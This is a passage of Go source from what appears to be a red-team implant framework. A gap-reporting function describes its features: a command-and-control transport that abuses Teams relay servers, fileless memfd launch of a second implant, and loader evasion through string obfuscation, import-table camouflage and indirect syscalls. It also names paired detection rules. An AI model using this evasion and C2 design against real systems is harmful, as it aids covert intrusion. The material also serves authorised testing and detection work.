	// technique and not of the bridge leg.
	//
	// THIS IS THE CONTRACT'S IMPLEMENTATION FOR THIS FEATURE, not a caveat
	// paragraph. The technique is published and signatured, three of the
	// numbers behind it were never measured at all, and the one ceiling that
	// matters is a server's claim. None of that may be softened: a reader who
	// takes the feature at face value after reading these two entries has been
	// told the truth, and that is the only standard that applies here.
	//
	// THE CITATION, which the entry below deliberately does NOT carry:
	// Symantec, "Hidden in Teams" (2026-06-16), documenting Backdoor.Turn — a
	// Go backdoor used in a DragonForce intrusion that takes an anonymous
	// Teams visitor token, uses Microsoft's own TURN relay for connection
	// setup and then runs a QUIC session to its C2. The spec quotes it at
	// docs/superpowers/specs/2026-11-05-gjallarhorn-teams-relay-transport-design.md:42.
	//
	// It lives here and not in the string because the string is linked into
	// every rascal, untagged ones included (rascal/main.go calls Lint and
	// RestGaps on a loaded profile), while a comment is not: a stripped build
	// carries no comment. The REQUIREMENT is that the surface name the dated
	// publication and refuse to sell this as stealth, and the entry does both
	// with the date and the facts. What the proper nouns add on top of that is
	// the citation, whose only readers are a developer in this file or an
	// operator reading the builder pane — both of whom can be here. What they
	// cost is a ransomware crew's name in a recovered sample from an
	// authorised engagement: attribution-confusing material in an artefact
	// whose whole premise is carrying nothing that reveals intent. Keeping
	// the facts and dropping the names is not a softening; the measured
	// string-table counts are in the task report.
	//
	// THE PAIRED RULES ARE WRITTEN, AND WHAT THEY LACK IS A NUMBER. Paired
	// detection for this feature is
	// detection/sigma/teams_relay_credential_fetch.yml (the credential pair),
	// detection/sigma/teams_relay_sibling_process.yml (the parent/child
	// shape) and detection/yara/rly_artefact.yar (the build-tag string
	// table). All three are in the tree, and NONE has a measured
	// false-positive rate: there is no proxy or endpoint telemetry here from
	// an estate with real Teams users, and the credential rule's strongest
	// clause rests on a process field many proxies do not log at all. Both
	// entries below must therefore say the rules exist AND that their
	// false-positive rate is unmeasured. An entry that claimed the rules make
	// this technique safe would be the same inversion of what RestGaps is for
	// as the "not written" clause it replaced.
	if isRelayTransport(p.Network.Transport) {
		gaps = append(gaps, "network.transport: the relay transport is REAL and MEASURED, and it is also a PUBLISHED, SIGNATURED technique — it is not a stealth win and this framework will not report it as one. "+
			"EXPOSURE: the technique was documented on 2026-06-16 by a commercial endpoint vendor — a Go backdoor used in a ransomware intrusion that takes an anonymous visitor token, uses a conferencing provider's own relay for connection setup and then runs a QUIC session to its C2. That is, to the packet, what this transport does. Signatures exist. (The write-up's vendor, actor and title are in the source, on the RestGaps relay block, and deliberately not in this string: they are a citation, and a citation in a runtime string is a proper noun in every stripped artefact.) THE PAIRED DETECTION IS WRITTEN AND SHIPS BESIDE THE CAPABILITY: the rule that keys on the same credential pair this technique must issue — the visitor POST with an empty bearer and the explicit-login header, then the token GET carrying the skype token, from a process that is neither a browser nor a conferencing client — plus the rule for the sibling's parent/child shape and a YARA rule for the build-tag string table. THEIR FALSE-POSITIVE RATE IS UNMEASURED, and that is not a formality: no proxy or endpoint telemetry from an estate with real Teams users exists here to measure against, and the credential rule's strongest clause rests on a process field many proxies do not log at all. A rule with no number beside it is an assertion, each rule's own falsepositives block says so, and none of this makes the transport quieter — it makes the cost legible to the side that has to find it. The three filenames are named in the source beside this entry. "+
			"THE PROXY BYPASS IS UNMEASURED. The premise of the whole technique is that enterprises exempt this destination from TLS inspection and let it bypass the proxy, on the vendor's own advice — but the spike ran on a network with NO TLS-inspecting proxy in the path, so that premise is unverified here. \"It gets through inspection\" is a property of the target's configuration, never of this code, and must not be claimed without naming the appliance it was measured against. "+
			"MEASUREMENT SCOPE, one host, one network, one day (2026-11-05): only egress region `emea` / partition `emea01` was tested and other partitions are untested; both peers shared ONE egress IP, so two distinct egress IPs are UNTESTED — RFC 8656 keys permissions on the peer's address so it should not matter, but anti-abuse logic is not the RFC; throughput (1.71-1.99 MB/s, 0.0 % loss over 2.4 MB) is one point and not a curve. "+
			"THE PERSISTENT CEILING IS A CLAIM, NOT AN OBSERVATION: seven days is the server's stated `expires` of 604800 s on the credential it issues, and the longest allocation this transport has actually been measured holding is 90 seconds. At the ceiling it re-fetches, re-allocates and re-signals, and the gap while it does is unreachability, not a solved problem. "+
			"PREREQUISITES: a binary built with -tags relayalt — an untagged build cannot start it, by design, because the relay hostname and the two API paths are the strongest YARA material here and have no business in a build that never uses them — and the mesh PSK (-psk), which seals every signaling frame, derives both rendezvous labels and names the multiaddr protocol. rly_signal `site` additionally needs the trusted-site backend configured AND its token present on the AGENT side, where agents today only beacon: an out-of-band provisioning step, not a flag. "+
			"IT CANNOT BOOTSTRAP A HOST WITH NO OTHER LIVE CHANNEL. The trusted-site and polling channels make it nearly bootstrap-capable — a slow channel pulls up a fast one with no mesh required — but a host whose last remaining channel is already dead cannot be resurrected by this. "+
			"THE WORK-HOURS WINDOW GATES CONTINUOUSLY and is not an entry test: when one is set the allocation is released as the window closes and taken again when it reopens, so a `persistent` node is UNREACHABLE over this transport outside its window and a peer dialling it gets a refusal naming the window and when it reopens. That is the intended trade and not a defect — a host holding an allocation to a conferencing relay around the clock while sitting in no meeting is the anomaly the window exists to avoid. The window fires only when it was explicitly set (work_hours_start != work_hours_end, or -work-hours on the command line); -rly-anytime skips it and says so in the log. "+
			"DELIVERY OF THE SETTINGS THEMSELVES: REAL by either route. RascalFlags() renders all five rly_* fields into a launch line, and `rascal -profile <file.yaml>` (or a kitgen-baked profile) fills each of those flags not given on the command line; an explicit flag overrides that flag and nothing else. A profile-supplied setting counts as the operator having asked, so rly_idle_ms beside rly_lifetime: persistent is REFUSED from a profile exactly as it is from a flag rather than being silently zeroed. An explicit -transport overrides the profile's transport; the profile's rly_* settings still apply when the resulting transport is a relay mode and are DROPPED when it is not, which is the same rule the ovl_* settings follow. The file is validated on its own terms whatever the command line says: an unknown transport, or rly_* settings beside its own non-relay transport, is fatal with a \"profile:\" error. "+
			"NOT hot-reloadable either way: a SIGHUP re-read leaves the running transport as it started")

		// The sibling, per target OS. This is the one gap in this feature that
		// differs by GOOS, and it differs for a reason that has nothing to do
		// with the relay: fileless launch is a Linux memfd facility and the
		// other two targets fall back to a file.
		sibling := "network.transport.sibling: the capability normally reaches a host as a SIBLING KIT the existing rascal launches — a second rascal built -tags relayalt and started -transport rly+tcp, meeting the original on the local mesh over 127.0.0.1 — because the transport set is fixed at startup and a rascal started on tcp can never be made to open a relay tunnel later. "
		sibling += "THE COMMAND IS `rly deliver`, in the `lateral` capability group beside `deploy`, and its --scope allowlist is mandatory and default-deny like `deploy`'s. THE SIBLING'S CAPSET IS THE NARROWEST ONE THERE IS (`--capset sleeper`): it keeps `core` — the mesh, the bridge, the IPC plane and the forwarding verbs, which is all a route needs — and no gateable capability at all. Two of those exclusions are load-bearing rather than tidy. Dropping `lateral` means a sibling BUILT TO THAT RECIPE cannot deliver a sibling — and the honest scope of that is BUILD DISCIPLINE, NOT A CHECK, because an earlier version of this entry claimed a structural absence it does not have: the launcher validates only the image's magic bytes, so a `full`-capset kit handed to `rly deliver --kit` comes up with `rly deliver` and the inherited PSK and can deliver again, and nothing in the launcher can tell. What bounds propagation on EVERY hop is the mandatory default-deny --scope allowlist (P5): no hop happens without an operator naming the host it lands on. That is the autonomy property, it is enforced, and it is the one claimed here. Dropping `bof` removes the runtime-extension path and with it the remote-injection API strings, which matters because the sibling binary is an artefact a defender can find. The price is that the sibling is a CLOSED BOX: anything else wanted on that host goes through the parent, or --via the sibling. It is a PROCESS and not an in-memory load on purpose — the in-memory loaders share one process-global execution slot and a tunnel is long-running by definition, so it would hold that slot for the whole engagement. One sibling per host; a second is refused naming the pid in the way. The mesh PSK reaches it through the parent's INHERITED environment and never on argv, which also means a parent whose PSK arrived as -psk on its own command line is refused rather than having its secret copied onto a child's argv — and the operator's own `--arg` passthrough refuses -psk, -transport and -bootstrap for the same reason, at the flag parser and again where argv is built. "
		switch goos {
		case "linux":
			sibling += "On linux the sibling is launched from a memfd, so the binary never lands on disk — and `rly deliver --from` streams the kit over the mesh file plane straight into memory, which is what makes that route fileless END TO END rather than only at exec. (`--kit` reads a file the operator already staged by some other route, which is not fileless and is not removed on close; it exists so a kit staged through an existing loader can be launched.) WHAT MEMFD DOES NOT HIDE, measured rather than assumed: /proc/<pid>/exe resolves to `memfd:<label> (deleted)`, the execve argument is the literal path /proc/self/fd/3, and comm ends up as the fd NUMBER because the kernel derives it from the basename of the exec path — a task whose comm is a bare integer is itself anomalous. argv[0] and the memfd label are operator-chosen; comm is not. "
		case "windows", "darwin":
			sibling += "On " + goos + " there is no memfd, so the sibling TOUCHES DISK: the staged-delivery path writes the image to a file in a 0700 temp directory and executes it (memfd on Linux, temp-file exec elsewhere). The launch REPORTS that path — `rly status` prints it and `rly close` removes it — so the artefact is named rather than left for the operator to find, and the only way to avoid it at all is to stage the kit through one of the existing loaders and launch it with `rly deliver --kit`. This asymmetry is a property of the platform, not of this feature, and it is reported rather than averaged away. On windows there is also no graceful stop to send, so a closed sibling is KILLED and its relay allocation lapses on the server's schedule instead of being released. "
		default:
			sibling += "On " + goos + " fileless launch is not implemented — memfd is a Linux facility — so assume the sibling TOUCHES DISK unless it is staged through an existing loader. "
		}
		sibling += "AND THE LOUDEST ARTEFACT THIS FEATURE PRODUCES IS NOT ON THE NETWORK: it is the parent/child process signature — a DIRECT child of the implant (same user, same session, no shell or interpreter in between) whose argv carries -transport rly+tcp and a LOOPBACK -bootstrap multiaddr (/ip4/127.0.0.1/tcp/… , or /ip6/::1/tcp/… where the parent's loopback mesh leg is v6-only — the launcher accepts either and a rule keying on only one family is silent on the other), holding TWO sockets at once: a loopback TCP connection to its own parent, and a sustained TLS session to a conferencing relay while no conferencing client is running on the host and nothing in its ancestry is a user session or a browser. THAT PAIR is the part that does not occur by accident, and it is readable from process and socket telemetry with no inspection of the relay traffic at all. That is a stronger signal than the transport's traffic or even the credential pair, because it is a process relationship and EDR telemetry sees process relationships well. THE PAIRED RULE FOR EXACTLY THAT SHAPE IS NOW WRITTEN and ships with this capability: it keys on the launch argv, on the sustained TLS session to the relay front end on 443 from a process that is not a conferencing client, and on linux additionally on the memfd provenance named above. ITS FALSE-POSITIVE RATE IS UNMEASURED — it has never been run against a real estate's process or network telemetry, only against this artefact — so it is an assertion with no number beside it and a reason to look rather than a finding. Two halves of the shape a stateless rule cannot express at all are written out in the rule as a host hunt instead of pretended into a condition: that NO conferencing client is running is host state and not an event, and the loopback peering is usually filtered out of endpoint network telemetry. Writing the rule does not make this delivery path quieter; the parent/child pair is still the loudest thing here. The sibling binary is also its own YARA artefact, carrying the relay strings by necessity — it exists to carry them — and detection/yara/rly_artefact.yar matches it, including the narrow capset's two measured ABSENCES."
		gaps = append(gaps, sibling)
	}
	if p.Network.PollJitterPct > 0 {
		gaps = append(gaps, "network.poll_jitter_pct: REAL + portable — the HTTPS polling client draws inside [poll_min,poll_max] then nudges ±this percent (pkg/polling applyJitter, floored 100ms), so the effective delay can fall outside the fence and the min/max clamp isn't itself a timing IOC. HONEST SCOPE: applies to the HTTPS-polling fallback cadence ONLY — the P2P mesh (GossipSub heartbeat), LoTS and Teams-log channels have their own timing and are NOT shaped by this knob. The whole polling cadence (fence + this jitter + the log-normal σ/cap/burst/schedule) is hot-reloadable via SIGHUP on Unix (pkg/polling UpdateTiming)")
	}
	// Loader hardening: BUILD-TIME only, and only when the profile is consumed by
	// `kitgen generate --mode nim-loader`. These knobs shape the native Nim loader
	// PE, never the running rascal — so they are honestly inert for a plain
	// stageless/staged build. Report each so an operator who set them on a non-
	// nim-loader profile learns they did nothing.
	if p.Loader.StrObf {
		gaps = append(gaps, "loader.strobf: nim-loader BUILD-TIME only — compile-time XOR-obfuscates the loader's string literals (kitgen --loader-strobf / -d:strobf). Obfuscation, NOT crypto: the XOR key ships in the loader, so an analyst recovers the strings; it dents static string/entropy ML features and raises triage cost. No effect outside `--mode nim-loader`.")
	}
	if p.Loader.IATCamouflage {
		gaps = append(gaps, "loader.iat_camouflage: nim-loader BUILD-TIME only — pads the loader PE's import table with benign imports across 5 DLLs (user32/gdi32/advapi32/shell32/version) so a static-PE ML classifier sees an ordinary application (kitgen --loader-iat-camouflage / -d:camouflage; per-build random mask = IAT polymorphism). Shifts a STATIC score only; does NOT hide the operational imports that remain, nor defeat behavioural/EDR telemetry. No effect outside `--mode nim-loader`.")
	}
	if p.Loader.IndirectSyscalls {
		gaps = append(gaps, "loader.indirect_syscalls: nim-loader BUILD-TIME only, COMPILE-VERIFIED ONLY — routes the loader's OWN sleep-mask VirtualAlloc/VirtualProtect through an ntdll syscall gadget (Hell's/Halo's Gate; kitgen --loader-indirect-syscalls / -d:indirectSyscalls). Structurally faithful but never detonated here; the SSN/gadget globals assume single-threaded startup use. Does NOT touch the Go rascal (separate process) and does NOT make fileless PE exec possible. No effect outside `--mode nim-loader`.")
	}

	// The profile→kit path is now closed (ADV-6): `kitgen generate --profile
	// <file.yaml>` bakes the whole profile into the stageless rascal (base64 in
	// main.profileDefaultB64), and `rascal -profile <file.yaml>` loads it at
	// runtime, so the network/disguise/keying shape ships with the implant with
	// no manual RascalFlags plumbing. Nothing to report here anymore.

	return gaps
}
